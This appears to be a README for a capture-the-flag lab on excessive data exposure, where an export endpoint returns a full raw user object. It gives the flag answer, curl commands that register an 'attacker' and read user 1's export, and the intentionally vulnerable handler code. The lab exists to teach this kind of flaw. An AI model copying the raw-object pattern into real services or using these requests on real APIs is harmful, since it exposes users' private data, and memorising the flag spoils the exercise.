# Excessive Data Exposure — Medium

**Category:** 07-api
**Flag:** `FLAG{excessive_data_exposure_medium_ok}`

## Objective

The profile endpoint is fixed now — only id, username, email. There's
also a "download your data" export feature.

## Run

```bash
./run.sh   # port 15002
```

## Curl

```bash
curl -s -X POST http://localhost:15002/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:15002/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:15002/api/users/1/export -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
app.get('/api/users/:id/export', auth, (req, res) => {
  res.json(user);   // 🚨 same raw-object exposure, never fixed here
});
```

The fix landed on the endpoint someone noticed. A separate feature,
built around the same time but by someone else (or just not
revisited), does the exact same unsafe thing. Fixing a vulnerability
in one place doesn't fix the pattern everywhere it was copied.
